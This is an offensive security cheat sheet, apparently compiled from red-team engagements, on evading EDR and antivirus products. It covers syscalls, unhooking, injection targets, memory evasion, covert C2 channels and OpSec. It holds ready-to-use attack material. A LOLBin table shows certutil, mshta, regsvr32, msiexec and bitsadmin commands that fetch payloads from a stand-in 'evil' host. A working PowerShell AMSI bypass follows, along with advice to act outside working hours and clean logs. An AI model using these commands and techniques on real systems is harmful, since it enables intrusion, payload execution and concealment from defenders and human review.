# EDR/AV Evasion and Covert Operations Quick Reference

> Source: summaries of multiple red team field experiences (2024-2026)
> Scope: refer to this when operating in an environment protected by EDR/AV

---

## Detection Layers and Corresponding Evasion

| Detection layer | What the EDR does | Evasion approach |
|--------|-----------|---------|
| Static signatures | Match hashes/features of known malicious files | Custom compilation, encrypted payloads, modified features |
| User-mode hooks | Hook ntdll.dll to monitor API calls | Direct syscalls / unhooking / bundled ntdll |
| Kernel callbacks | Register process/thread/image-load callbacks | Callback removal (requires a driver) / injection into legitimate processes |
| ETW | Collect events via ETW | Patch EtwEventWrite / disable providers |
| Behavioral analysis | Analyze call sequences and behavior patterns | Delayed execution / spread-out operations / mimic normal behavior |
| Memory scanning | Periodically scan process memory | Heap encryption / encrypt payload while sleeping / module stomping |
| Network detection | Analyze outbound traffic features | Domain fronting / tunneling over legitimate services / encryption |

---

## Practical Evasion Techniques

### 1. Direct Syscalls (Bypassing User-Mode Hooks)

```
原理：不通过 ntdll.dll，直接用 syscall 指令调用内核
工具：SysWhispers3 / HellsGate / TartarusGate
效果：绕过所有用户态 Hook
```

### 2. Unhooking (Restoring the Original ntdll)

```
方法 A：从磁盘重新映射 ntdll.dll
方法 B：从 KnownDlls 目录加载干净副本
方法 C：从挂起的进程中复制 .text 段
效果：恢复被 Hook 的 API 到原始状态
```

### 3. Process Injection (Choosing Low-Monitoring Targets)

```
推荐注入目标（低监控）：
- RuntimeBroker.exe
- sihost.exe
- taskhostw.exe
- explorer.exe（风险稍高）

避免注入：
- lsass.exe（高度监控）
- svchost.exe（部分 EDR 重点关注）
- powershell.exe / cmd.exe
```

### 4. Module Stomping

```
原理：将 payload 写入已加载的合法 DLL 的 .text 段
效果：内存扫描时看到的是合法模块，不是可疑的 RWX 内存
```

### 5. Sleep Encryption (Ekko/Zilean)

```
原理：beacon sleep 期间加密自身内存
效果：内存扫描时找不到 payload 特征
实现：注册 Timer 回调，sleep 前加密，唤醒后解密
```

### 6. Call Stack Spoofing

```
原理：伪造调用栈，使 API 调用看起来来自合法代码
效果：绕过基于调用栈的行为检测
```

---

## Covert C2 Traffic

| Technique | Principle | Detection difficulty |
|------|------|---------|
| Domain fronting | The SNI and Host header of an HTTPS request differ | High |
| Cloudflare Workers | Relayed via CF, looks like normal HTTPS | High |
| Azure/AWS legitimate services | Use cloud service APIs as a C2 channel | Very high |
| DNS over HTTPS | C2 data encoded in DNS queries | Medium |
| WebSocket | Long-lived connection blended into normal web traffic | Medium |
| ICMP tunneling | Data hidden in ICMP packets | Low (easily detected) |

---

## LOLBins (Living Off the Land)

Use legitimate programs built into the system to perform malicious operations:

| Program | Purpose | Command example |
|------|------|---------|
| certutil | Download files | `certutil -urlcache -split -f http://evil/payload.exe` |
| mshta | Execute HTA | `mshta http://evil/payload.hta` |
| rundll32 | Load DLLs | `rundll32 evil.dll,EntryPoint` |
| regsvr32 | Load SCT | `regsvr32 /s /n /u /i:http://evil/file.sct scrobj.dll` |
| wmic | Remote execution | `wmic /node:target process call create "cmd"` |
| msiexec | Install MSI | `msiexec /q /i http://evil/payload.msi` |
| bitsadmin | Download files | `bitsadmin /transfer job http://evil/payload.exe C:\payload.exe` |
| forfiles | Execute commands | `forfiles /p c:\windows /m notepad.exe /c "cmd /c calc.exe"` |

---

## AMSI Bypass (PowerShell)

```powershell
# 经典 Patch（可能被签名检测）
$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$b = $a.GetField('amsiInitFailed','NonPublic,Static')
$b.SetValue($null,$true)

# 更隐蔽的方式：反射修改 AmsiScanBuffer
# 或使用 PowerShell 降级到 v2（无 AMSI）
powershell -version 2
```

---

## Operational Security (OpSec) Principles

1. **Minimal action principle** — do not touch what you do not have to, and do not create new credentials when existing ones suffice
2. **Time windows** — operate outside the target's working hours (reduces the chance of human review)
3. **Blend traffic** — mimic normal business traffic in C2 communication frequency and size
4. **Tools stay off disk** — execute in memory and wipe after use
5. **Log awareness** — know what logs each operation produces; avoid them in advance or clean up afterward
6. **Honeypot recognition** — identify honeypots before operating (unusually open services, overly tempting credentials)
7. **Staged operations** — do not complete all steps at once; spread them across multiple time periods
